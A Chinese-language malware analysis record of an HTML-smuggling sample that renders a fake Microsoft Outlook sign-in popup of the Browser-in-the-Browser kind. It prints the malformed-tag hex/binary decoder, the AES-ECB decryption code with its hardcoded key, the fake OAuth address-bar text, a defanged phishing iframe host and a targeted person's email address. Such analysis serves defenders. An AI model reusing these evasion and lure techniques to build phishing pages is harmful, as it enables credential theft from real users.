# [sample] WebHTML_HTMLSmuggling_MalformedTag_MixedHexBinary_287691ad（127KB 畸形标签 HTML 走私与 AES-ECB 解密高仿 Outlook BitB OAuth 钓鱼弹窗实样）

* **攻击类型**：其他用户行为诱骗 · HTML 走私与 Browser-in-the-Browser（BitB）伪造登录弹窗钓鱼（畸形脚本标签解析差异绕过 + 十六进制/7位二进制混编数组 + AES-128-ECB 运行期文档覆写 + 伪造 Microsoft OAuth 弹窗套嵌远程钓鱼页）
* **活跃时间与地区**：2024-10-02 首次捕获（MalwareBazaar，原始提交文件名 `27987136e29b3032ad40982c8b7c2e168112c9601e08da806119dcba615524b5.html`） · 静态硬编码默认锚点邮箱指向印度机构域（`sonu@nsdcindia.org`）；原档案未披露具体受害规模、感染量与涉案金额
* **涉事软件与样本**：
  * **伪装应用与页面载体**：高仿 `Microsoft Outlook` / `Microsoft Online` OAuth 授权登录浏览器弹窗（标题文案 `Sign in to Outlook`，假地址栏展示 `https://login.microsoftonline.com/common/oauth2/authorize?...`，单包体积 `126,906` 字节，加密归档 SHA-256 `ffad2282b73312a31897fbe34b748624de3425177b986dadbf1faf066c8243f0`）
  * **恶意家族**：`MalformedTag-HTMLSmuggling`
  * **外部依赖与钓鱼基础设施（已去活）**：二阶段脚本加载 `hxxps://cdnjs[.]cloudflare[.]com/ajax/libs/crypto-js/4[.]1[.]1/crypto-js[.]min[.]js` 与 `hxxps://ajax[.]googleapis[.]com/ajax/libs/jquery/3[.]5[.]1/jquery[.]min[.]js`；内嵌 `<iframe>` 通过开放跳转服务 `hxxps://href[.]li/?` 跳往远程钓鱼站点 `hxxps://9zg[.]aforenotedc[.]ru/oBVboBDZoE8nn9Lnp8eBs/` 并附带受害者邮箱 Base64 哈希片段
  * **SHA-256**：`287691ade84c692b9ea3af2bee22096d13584c817fcb7c908c3c4c17c582aa5f`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/raw_archives/MalformedTag-HTMLSmuggling_287691ade84c_287691ade84c692b9ea3af2bee22096d13584c817fcb7c908c3c4c17c582aa5f.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/payloads/MalformedTag-HTMLSmuggling_287691ade84c692b.html`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：畸形脚本标签逃逸检测与混合进制脚本还原

* **行为序列与强迫交互**：
  1. 攻击者投递本地 HTML 文件，文件头部刻意前置空行并构造畸形开闭标签 `</script/script><script ~~~>`，利用现代浏览器 HTML5 容错解析与严格 XML/正则安全网关之间的解析差异（Parser Differential）规避静态扫描提取。
  2. 浏览器执行 `let arr = [...]` 中的 `14,934` 项混编字符数组（交替混用十六进制编码如 `'3c'`、`'72'` 与 7 位二进制编码如 `'1110011'`、`'1100011'`），通过判定 `mixed[0] != '1'` 逐项调用 `String.fromCharCode` 还原二阶段脚本并经 `document.write(decodedHtml)` 写入文档流。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段可见页面文案（本阶段为纯隐匿解码加载）。

#### 阶段 2：加载 CryptoJS 执行 AES-128-ECB 运行期页面重绘

* **行为序列与强迫交互**：
  1. 阶段 1 解码出的脚本先引用外部 CDN 上的 `crypto-js/4.1.1/crypto-js.min.js`，随后定义长达 `10,848` 字节密文对应的 Base64 常量 `u` 与硬编码 16 字节密钥 `a = "8527412153049366"`。
  2. 在 `window.onload` 触发函数 `q()` 时，脚本使用 `CryptoJS.mode.ECB` 与 `CryptoJS.pad.Pkcs7` 对 `u` 原地解密，还原出 `10,843` 字节的核心钓鱼 HTML 源码，并调用 `document.open(); document.write(x); document.close();` 彻底覆写当前文档。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段可见页面文案（用户端仅见页面一瞬完成重绘）。

#### 阶段 3：渲染可拖拽高仿 Microsoft Outlook BitB OAuth 弹窗

* **行为序列与强迫交互**：
  1. 解密后的 HTML 在页面内构建伪造桌面浏览器子窗口容器 `#fennec`（带阴影与可切换 `70%`/`40%` 宽度的最大化逻辑），顶部黑色标题栏 `#tulip` 嵌入微软四色徽标 SVG、标题「Sign in to Outlook」及模拟窗口按钮 `—`、`□`、`X`。
  2. 标题栏下方伪造深色浏览器地址栏 `#quartz`，左侧嵌入灰色锁形安全图标 SVG，并通过带杂音注释的 `atob(...)` 片段拼接输出看似合法的微软 OAuth 授权网址（`https://login.microsoftonline.com/common/oauth2/authorize?...`）；页面同时借助 jQuery 监听标题栏鼠标按下与移动事件，使假弹窗支持在页面内真实拖拽。
* **真实诱骗原话 / 界面文案**：

> **【Browser-in-the-Browser 伪造浏览器窗口与地址栏文案（AES 解密载荷实测）】**
> * `"Sign in to Outlook"`（英语，伪造子窗口标题栏：“登录到 Outlook”）
> * `"https://login.microsoftonline.com/"`（英语，伪造地址栏高亮域名）
> * `"common/oauth2/authorize?client_id=00000002-0000-0ff1-ce00-000000000000&redirect_uri=https%3a%2f%2foutlook.office365.com%2fowa%2f&resource=00000012-0000-0ff1-ce00-000000000000&response_mode=form_post&response_type=code+id_token&scope=openid&msafed=1&msaredir=1&client-request-id=9429691b-48a9-6f80-c5d8-8475d5cc1195&protectedtoken=true&claims=%7b%22id_token%22%3a%7b%22xms_cc%22%3a%7b%22values%22%3a%5b%22CP1%22%5d%7d%7d%7d&nonce=638197709139143086.cd86cb89-3892-416b-9599-3d8a49527d72&state=DYu5DcAwDMTkGBlH8S_pxvHTp8z7EUASuOICEUX3ckP2kEqzAtWM4vSWTZ59TPYycDMI9yKLMeDz2OwAVY_W4N87vd9MPw"`（英语，伪造 OAuth 授权地址路径参数）

#### 阶段 4：读取 URL 邮箱哈希并嵌入远程钓鱼 iframe 收集凭据

* **行为序列与强迫交互**：
  1. 核心脚本读取浏览器当前 `location.hash`（若为空则自动回退赋值默认目标邮箱哈希 `#c29udUBuc2RjaW5kaWEub3Jn`，即 Base64 解码后的 `sonu@nsdcindia.org`）。
  2. 脚本向 `#fennec` 容器内动态插入无边框 `<iframe id="quince">`，其 `src` 指向 `hxxps://href[.]li/?hxxps://9zg[.]aforenotedc[.]ru/oBVboBDZoE8nn9Lnp8eBs/` 并拼接目标邮箱哈希片段，引导受害者在伪造 Microsoft OAuth 弹窗框内输入邮箱密码或令牌完成凭据窃取（静态边界：远端 `9zg.aforenotedc.ru` 返回的具体表单页面未包含在本地单包 HTML 内）。
* **真实诱骗原话 / 界面文案**：原文及本地实样未包含远端 `iframe` 内加载的密码输入表单话术。

---

### 真实样本静态逆向与代码对抗特征

* **第一层：畸形标签与十六进制/7位二进制混编解码器**：
  * 文件首尾均包裹在畸形标签 `</script/script><script ~~~> ... </script ~~~>` 中，利用首字符是否为 `'1'` 在十六进制与 7 位二进制之间动态切换解码，使纯单进制或常规 `<script>` 正则提取失效：
  ```html
  </script/script><script ~~~>
  let arr = ['3c', '1110011', '1100011', '72', '1101001', '70', '74', '20', ...];
  let decodedHtml = "";
  for(let mixed of arr){
      let isHex = mixed[0] != '1';
      if(isHex){
          decodedHtml += String.fromCharCode(parseInt(mixed, 16));
      }else{
          decodedHtml += String.fromCharCode(parseInt(mixed, 2));
      }
  }
  document.write(decodedHtml);
  </script ~~~>
  ```
* **第二层：AES-128-ECB 运行期解密重绘**：
  * 混合数组解码出完整 JavaScript 加载器，依赖外部 `crypto-js/4.1.1` 使用硬编码密钥 `"8527412153049366"` 对 `u` 解密并重写 DOM：
  ```javascript
  const u = "ZRpCtVcXTnmht3xMzmfppBUD8UsULdGpH5PIDa3f94Vn6D+5...";
  const a = "8527412153049366";
  function p(d, h) {
      const b = CryptoJS.enc.Base64.parse(d);
      const m = CryptoJS.enc.Utf8.parse(h);
      const v = CryptoJS.AES.decrypt({ciphertext: b}, m, {mode: CryptoJS.mode.ECB, padding: CryptoJS.pad.Pkcs7});
      return v.toString(CryptoJS.enc.Utf8);
  }
  function q() { const q = document; const x = p(u, a); q.open(); q.write(x); q.close(); }
  window.onload = q;
  ```
* **第三层：注释混淆 `atob` 与 BitB 伪造地址栏及 `href.li` 中转 iframe**：
  * 解密得到的 BitB 页面故意采用自然生物/植物名词作为 DOM ID（`#fennec`、`#tulip`、`#quartz`、`#ficus`、`#yam`、`#quince`、`#narwhal`、`#warbler`、`#birch`），并在 `atob(...)` 字符串拼接中插入随机单词块注释（如 `/* penguin */`、`/* teak */`、`/* nutcracker */`）逃避静态 URL 关键词检索；外部钓鱼页则通过开放跳转跳板 `href.li` 隐藏最终托管站点 `9zg.aforenotedc.ru`。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本篇为基于原档案与本地实样静态解密的逆向分析档案）
* **真实下载样本**：
  * 本地样本总库原始归档（SHA-256：`287691ade84c692b9ea3af2bee22096d13584c817fcb7c908c3c4c17c582aa5f`；加密归档 SHA-256：`ffad2282b73312a31897fbe34b748624de3425177b986dadbf1faf066c8243f0`）：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/raw_archives/MalformedTag-HTMLSmuggling_287691ade84c_287691ade84c692b9ea3af2bee22096d13584c817fcb7c908c3c4c17c582aa5f.zip`
  * 本地样本总库解包载荷：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/payloads/MalformedTag-HTMLSmuggling_287691ade84c692b.html`
